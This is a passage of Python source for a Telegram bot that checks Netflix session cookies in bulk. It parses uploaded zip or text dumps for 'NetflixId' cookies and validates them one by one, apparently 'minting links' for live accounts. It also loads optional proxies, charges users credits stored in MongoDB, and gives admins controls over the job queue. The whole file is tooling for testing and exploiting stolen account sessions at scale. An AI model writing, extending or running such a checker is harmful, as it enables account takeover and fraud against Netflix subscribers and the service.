                    tg_send(nbot, nchat, started_note)
                except Exception:
                    pass
        else:
            try:
                tg_send(nbot, nchat, started_note)
            except Exception:
                pass
        t = threading.Thread(target=run_bulk_job, args=(nbot, nchat, nbundles, nuid))
        t.daemon = True
        t.start()


def enqueue_bulk(bot, chat_id, bundles, user_id):
    global BULK_RUNNING, BULK_ACTIVE_USER
    need = len(bundles or [])
    if need <= 0:
        try:
            tg_send(bot, chat_id, premium_err("No cookies", ["Nothing to check in that payload."]))
        except Exception:
            pass
        return
    if not is_admin(user_id):
        bal = get_credits(user_id)
        if bal < need:
            try:
                tg_send(
                    bot,
                    chat_id,
                    premium_err(
                        "Not enough credits for bulk",
                        [
                            "Cookies · " + h_code(str(need)),
                            "Need · " + h_code(str(need)),
                            "Balance · " + h_code(str(bal)),
                            "Ask admin · " + h_code("/grant"),
                        ],
                    ),
                )
            except Exception:
                pass
            return
    with BULK_LOCK:
        if BULK_RUNNING:
            item = [bot, chat_id, bundles, user_id, None]
            BULK_QUEUE.append(item)
            pos = len(BULK_QUEUE)
            try:
                m = tg_send(
                    bot,
                    chat_id,
                    premium_info(
                        "Bulk queued",
                        [
                            "Position · " + h_code(str(pos)),
                            "Cookies · " + h_code(str(need)),
                            "Updates when a job ahead finishes.",
                            "Cancel · " + h_code("/cancel"),
                        ],
                    ),
                )
                item[4] = m.message_id
            except Exception:
                pass
            return
        BULK_RUNNING = True
        BULK_ACTIVE_USER = user_id
    t = threading.Thread(target=run_bulk_job, args=(bot, chat_id, bundles, user_id))
    t.daemon = True
    t.start()


def cmd_cancel(update, context):
    uid = update.effective_user.id
    mine = []
    with BULK_LOCK:
        hit_active = BULK_ACTIVE_USER == uid
        mine = [item for item in BULK_QUEUE if len(item) >= 4 and item[3] == uid]
        if mine:
            BULK_QUEUE[:] = [item for item in BULK_QUEUE if not (len(item) >= 4 and item[3] == uid)]
        if hit_active:
            BULK_CANCEL_USERS.add(uid)
    if not hit_active and not mine:
        tg_reply(
            update,
            premium_info("Nothing to cancel", ["No bulk running or queued for you."]),
        )
        return
    for item in mine:
        if len(item) < 5 or not item[4]:
            continue
        qbot, qchat, qmid = item[0], item[1], item[4]
        try:
            qbot.edit_message_text(
                chat_id=qchat,
                message_id=qmid,
                text=premium_warn("Queued bulk cancelled", ["Removed from queue."]),
                parse_mode=PARSE_HTML,
                disable_web_page_preview=True,
            )
        except Exception:
            pass
    try:
        _notify_queue_positions()
    except Exception:
        pass
    body = []
    if hit_active:
        body.append("Running bulk stops after the current cookie.")
        body.append("You will get a cancelled summary.")
    if mine:
        body.append("Removed " + h_code(str(len(mine))) + " queued job(s).")
    tg_reply(update, premium_ok("Cancel received", body))


def _fmt_elapsed(seconds):
    try:
        s = int(max(0, seconds))
    except Exception:
        s = 0
    h = s // 3600
    m = (s % 3600) // 60
    sec = s % 60
    if h:
        return "{}h {:02d}m {:02d}s".format(h, m, sec)
    if m:
        return "{}m {:02d}s".format(m, sec)
    return "{}s".format(sec)


def cmd_live_bulks(update, context):
    if not is_admin(update.effective_user.id):
        tg_reply(update, premium_err("Admin only", ["This board is restricted."]))
        return
    now = time.time()
    body = []
    with BULK_LOCK:
        active_uid = BULK_ACTIVE_USER
        active_chat = BULK_ACTIVE_CHAT
        active_start = BULK_ACTIVE_START
        active_total = BULK_ACTIVE_TOTAL
        queue_snap = list(BULK_QUEUE)
        cancelling = set(BULK_CANCEL_USERS)
    if active_uid is not None:
        elapsed = _fmt_elapsed(now - active_start) if active_start else "—"
        flag = " · cancel pending" if active_uid in cancelling else ""
        body.append(h_bold("RUNNING" + flag))
        body.append("· user_id  " + h_code(str(active_uid)))
        body.append("· chat_id  " + h_code(str(active_chat)))
        body.append("· cookies  " + h_code(str(active_total)))
        body.append("· elapsed  " + h_code(elapsed))
        body.append("")
    else:
        body.append(h_bold("RUNNING") + " · none")
        body.append("")
    if queue_snap:
        body.append(h_bold("QUEUE") + " · " + h_code(str(len(queue_snap))))
        for i, item in enumerate(queue_snap, 1):
            qchat = item[1] if len(item) > 1 else "?"
            quid = item[3] if len(item) > 3 else "?"
            qn = len(item[2]) if len(item) > 2 and item[2] is not None else "?"
            body.append(
                "#{}. user {} · chat {} · cookies {}".format(
                    i, h_code(str(quid)), h_code(str(qchat)), h_code(str(qn))
                )
            )
        body.append("")
    else:
        body.append(h_bold("QUEUE") + " · empty")
        body.append("")
    body.append("Force cancel · " + h_code("/forcecancel <user_id>"))
    body.append(h_i("Target user is notified."))
    tg_reply(
        update,
        premium_info("Live bulk board", body),
        reply_markup=main_keyboard(update.effective_user.id),
    )


def cmd_forcecancel(update, context):
    if not is_admin(update.effective_user.id):
        tg_reply(update, premium_err("Admin only", ["This command is restricted."]))
        return
    args = context.args if context.args else []
    if not args:
        tg_reply(
            update,
            premium_info(
                "Force cancel",
                [h_code("/forcecancel <user_id>"), "Use Live Bulks to find ids."],
            ),
        )
        return
    try:
        target = int(args[0])
    except Exception:
        tg_reply(update, premium_err("Invalid input", ["user_id must be a number."]))
        return

    notify_bot = None
    notify_chat = None
    hit_active = False
    removed_q = 0

    with BULK_LOCK:
        if BULK_ACTIVE_USER == target:
            hit_active = True
            BULK_CANCEL_USERS.add(target)
            notify_bot = BULK_ACTIVE_BOT
            notify_chat = BULK_ACTIVE_CHAT
        kept = []
        for item in BULK_QUEUE:
            if len(item) >= 4 and item[3] == target:
                removed_q += 1
                if notify_bot is None:
                    notify_bot = item[0]
                    notify_chat = item[1]
                if len(item) >= 5 and item[4]:
                    try:
                        item[0].edit_message_text(
                            chat_id=item[1],
                            message_id=item[4],
                            text=premium_warn(
                                "Queued bulk cancelled by admin",
                                ["Your place in queue was removed."],
                            ),
                            parse_mode=PARSE_HTML,
                            disable_web_page_preview=True,
                        )
                    except Exception:
                        pass
            else:
                kept.append(item)
        BULK_QUEUE[:] = kept

    if not hit_active and removed_q == 0:
        tg_reply(
            update,
            premium_info(
                "No bulk found",
                ["user_id · " + h_code(str(target)), "Nothing running or queued."],
            ),
        )
        return

    if notify_bot is not None and notify_chat is not None:
        try:
            if hit_active:
                msg = premium_warn(
                    "Bulk cancelled by admin",
                    ["Running job stops after the current cookie."],
                )
            else:
                msg = premium_warn(
                    "Bulk cancelled by admin",
                    ["Your queued job was removed."],
                )
            tg_send(notify_bot, notify_chat, msg)
        except Exception:
            pass

    try:
        _notify_queue_positions()
    except Exception:
        pass

    body = ["user_id · " + h_code(str(target))]
    if hit_active:
        body.append("Running job marked stop.")
    if removed_q:
        body.append("Removed " + h_code(str(removed_q)) + " queued job(s).")
    body.append("User notified.")
    tg_reply(
        update,
        premium_ok("Force cancel", body),
        reply_markup=main_keyboard(update.effective_user.id),
    )


def extract_bundles_from_payload(data, filename=""):
    """Return list of cookie bundles from raw upload (zip or text)."""
    name = (filename or "").lower()
    raw = data
    if isinstance(raw, bytearray):
        raw = bytes(raw)

    bundles = []

    # ZIP support
    is_zip = name.endswith(".zip")
    if not is_zip and isinstance(raw, (bytes, bytearray)):
        is_zip = raw[:2] == b"PK"

    if is_zip:
        try:
            with zipfile.ZipFile(io.BytesIO(raw)) as zf:
                members = [i for i in zf.infolist() if not i.is_dir()]
                # prefer .txt first
                def sort_key(info):
                    base = info.filename.lower()
                    if base.endswith(".txt"):
                        return 0
                    if base.endswith(".netscape") or base.endswith(".cookies"):
                        return 1
                    return 2
                members.sort(key=sort_key)
                for info in members:
                    base = info.filename.split("/")[-1]
                    if base.startswith(".") or "__MACOSX" in info.filename:
                        continue
                    try:
                        content = zf.read(info)
                    except Exception:
                        continue
                    if not content or content[:2] == b"PK":
                        continue
                    try:
                        text_content = content.decode("utf-8", errors="ignore")
                    except Exception:
                        continue
                    # must look like cookies
                    if "NetflixId" not in text_content and "netflix" not in text_content.lower():
                        continue
                    if not text_content.strip():
                        continue
                    file_bundles = split_cookie_bundles(text_content)
                    if file_bundles:
                        bundles.extend(file_bundles)
                    else:
                        one = load_cookies(text_content)
                        if one:
                            bundles.append(one)
        except Exception as exc:
            raise ValueError("zip read failed: {}".format(exc))
        return bundles

    # plain text / bytes
    if isinstance(raw, (bytes, bytearray)):
        text_content = raw.decode("utf-8", errors="ignore")
    else:
        text_content = str(raw)
    return split_cookie_bundles(text_content)


def handle_document(update, context):
    doc = update.message.document
    if not doc:
        return

    try:
        file = context.bot.get_file(doc.file_id)
        data = file.download_as_bytearray()
    except Exception as e:
        tg_reply(update, premium_err("Download failed", [h_code(str(e)[:200])]))
        return

    uid = update.effective_user.id
    mode = get_mode(uid)
    filename = doc.file_name or ""

    if mode not in ("chk", "bulk"):
        tg_reply(
            update,
            premium_info(
                "Mode required",
                ["Tap Single Check or Bulk Check first, then send the file."],
            ),
            reply_markup=main_keyboard(update.effective_user.id),
        )
        return

    try:
        bundles = extract_bundles_from_payload(data, filename)
    except Exception as e:
        tg_reply(update, premium_err("Could not read file", [h_code(str(e)[:200])]))
        return

    if not bundles:
        tg_reply(update, premium_err("Parse failed", ["No cookies found in that file."]))
        return

    if mode == "bulk":
        USER_MODE[uid] = None
        enqueue_bulk(context.bot, update.effective_chat.id, bundles, update.effective_user.id)
        return

    USER_MODE[uid] = None
    ok, bal = take_credit(uid)
    if not ok:
        tg_reply(
            update,
            premium_err(
                "Not enough credits",
                [
                    "Need · " + h_code("1"),
                    "Balance · " + h_code(str(bal)),
                    "Ask admin · " + h_code("/grant"),
                ],
            ),
            reply_markup=main_keyboard(update.effective_user.id),
        )
        return
    status_msg = tg_reply(
        update,
        premium_info(
            "Checking cookie",
            [
                "Status · " + h_bold("LIVE"),
                "Credits left · " + h_code("∞" if is_admin(uid) else str(bal)),
            ],
            footer="Hold on — validating + minting links…",
        ),
    )
    result = check_single_cookie(bundles[0])
    reply_result(status_msg, result, update, context)
    if len(bundles) > 1:
        tg_reply(
            update,
            premium_info(
                "Note",
                [
                    "File had " + h_code(str(len(bundles))) + " cookies.",
                    "Single Check used the first.",
                    "Use Bulk Check for all.",
                ],
            ),
            reply_markup=main_keyboard(update.effective_user.id),
        )


def handle_text(update, context):
    text_data = (update.message.text or "").strip()
    uid = update.effective_user.id
    low = text_data.lower()

    norm = re.sub(r"^[^a-zA-Z/]+", "", low).strip()

    if norm in ("single check", "/chk", "chk") or low.endswith("single check"):
        return cmd_chk(update, context)
    if norm in ("bulk check", "/bulk", "bulk") or low.endswith("bulk check"):
        return cmd_bulk(update, context)
    if norm in ("cancel bulk", "/cancel", "cancel") or low.endswith("cancel bulk"):
        return cmd_cancel(update, context)
    if norm in ("status", "/status") or low.endswith("status"):
        return status(update, context)
    if norm in ("my credits", "credits", "/credits") or low.endswith("my credits"):
        return cmd_credits(update, context)
    if norm in ("grant",) or low.endswith("grant"):
        if not is_admin(uid):
            tg_reply(update, premium_err("Admin only", ["This action is restricted."]))
            return
        tg_reply(
            update,
            premium_info(
                "Grant credits",
                [h_code("/grant <user_id> <amount>"), "Example · " + h_code("/grant 123456789 50")],
            ),
        )
        return
    if norm in ("set credits", "setcredits") or low.endswith("set credits"):
        if not is_admin(uid):
            tg_reply(update, premium_err("Admin only", ["This action is restricted."]))
            return
        tg_reply(
            update,
            premium_info(
                "Set credits",
                [
                    h_code("/setcredits <user_id> <amount>"),
                    "Example · " + h_code("/setcredits 123456789 100"),
                ],
            ),
        )
        return
    if norm in ("user credits",) or low.endswith("user credits"):
        if not is_admin(uid):
            tg_reply(update, premium_err("Admin only", ["This action is restricted."]))
            return
        tg_reply(
            update,
            premium_info(
                "User credits",
                [h_code("/credits <user_id>"), "Example · " + h_code("/credits 123456789")],
            ),
        )
        return
    if norm in ("live bulks", "livebulks", "/bulks", "bulks") or low.endswith("live bulks"):
        return cmd_live_bulks(update, context)
    if norm in ("forcecancel", "/forcecancel") or low.startswith("/forcecancel"):
        return cmd_forcecancel(update, context)
    if norm in ("help", "/help", "/start", "start") or low.endswith("help") or low.endswith("start"):
        return start(update, context)

    mode = get_mode(uid)
    if mode not in ("chk", "bulk"):
        tg_reply(
            update,
            premium_info(
                "Mode required",
                ["Tap Single Check or Bulk Check first, then send cookies."],
            ),
            reply_markup=main_keyboard(update.effective_user.id),
        )
        return

    if mode == "bulk":
        bundles = split_cookie_bundles(text_data)
        if not bundles:
            tg_reply(update, premium_err("Parse failed", ["Could not parse cookies from text."]))
            return
        USER_MODE[uid] = None
        enqueue_bulk(context.bot, update.effective_chat.id, bundles, update.effective_user.id)
        return

    USER_MODE[uid] = None
    run_single(update, context, text_data)


def main():
    global VALID_PROXIES
    VALID_PROXIES = []
    # optional proxy file
    proxy_path = os.path.join(os.path.dirname(os.path.abspath(__file__)), "proxies.txt")
    if os.path.isfile(proxy_path):
        with open(proxy_path, "r") as fh:
            for line in fh:
                proxy = line.strip()
                if proxy and not proxy.startswith("#"):
                    VALID_PROXIES.append(proxy)
    if VALID_PROXIES:
        print("[*] Proxies: {}".format(len(VALID_PROXIES)))
    else:
        print("[*] Running without proxies")

    print("[+] Bot starting...")
    env_path = os.path.join(os.path.dirname(os.path.abspath(__file__)), ".env")
    if _ENV_LOADED:
        print("[*] Loaded .env from {}".format(env_path))
    else:
        print("[*] No .env at {} (using process env only)".format(env_path))
    if not BOT_TOKEN:
        print("[!] BOT_TOKEN missing")
        print("    Create .env next to bot.py with:")
        print("    BOT_TOKEN=123456:ABC...")
        print("    ADMIN_IDS=1319274974,5654731038")
        print("    MONGO_URI=mongodb+srv://...")
        print("    MONGO_DB=netflix_bot")
        print("    Or in this PowerShell:")
        print('    $env:BOT_TOKEN="123456:ABC..."')
        return
    if ":" not in BOT_TOKEN:
        print("[!] BOT_TOKEN format bad (need id:secret). length={}".format(len(BOT_TOKEN)))
        return
    print("[*] Token ok (id={})".format(BOT_TOKEN.split(":", 1)[0]))
    if not ADMIN_IDS:
        print("[!] ADMIN_IDS empty -- no admin commands")
    else:
        print("[*] Admins: {}".format(ADMIN_IDS))
    if not MONGO_URI:
        print("[!] MONGO_URI not set -- credits will fail until set")
    else:
        print("[*] MONGO_URI set (db={})".format(MONGO_DB))
        try:
            _credits_col()
            _users_col()
            _activity_col()
            print("[+] Mongo ready db={} collections=users,credits,activity".format(MONGO_DB))
        except Exception as exc:
            print("[!] Mongo connect failed: {}".format(exc))
    try:
        updater = Updater(BOT_TOKEN, use_context=True)
    except Exception as exc:
        print("[!] Updater failed: {}".format(exc))
        return
    dp = updater.dispatcher
    dp.add_handler(CommandHandler("start", start))
    dp.add_handler(CommandHandler("chk", cmd_chk))
    dp.add_handler(CommandHandler("bulk", cmd_bulk))
    dp.add_handler(CommandHandler("status", status))
    dp.add_handler(CommandHandler("cancel", cmd_cancel))
    dp.add_handler(CommandHandler("credits", cmd_credits))
    dp.add_handler(CommandHandler("grant", cmd_grant))
    dp.add_handler(CommandHandler("setcredits", cmd_setcredits))
    dp.add_handler(CommandHandler("bulks", cmd_live_bulks))
    dp.add_handler(CommandHandler("livebulks", cmd_live_bulks))
    dp.add_handler(CommandHandler("forcecancel", cmd_forcecancel))
    dp.add_handler(MessageHandler(Filters.document, handle_document))
    dp.add_handler(MessageHandler(Filters.text & ~Filters.command, handle_text))
    updater.start_polling()
    updater.idle()


if __name__ == "__main__":
    main()
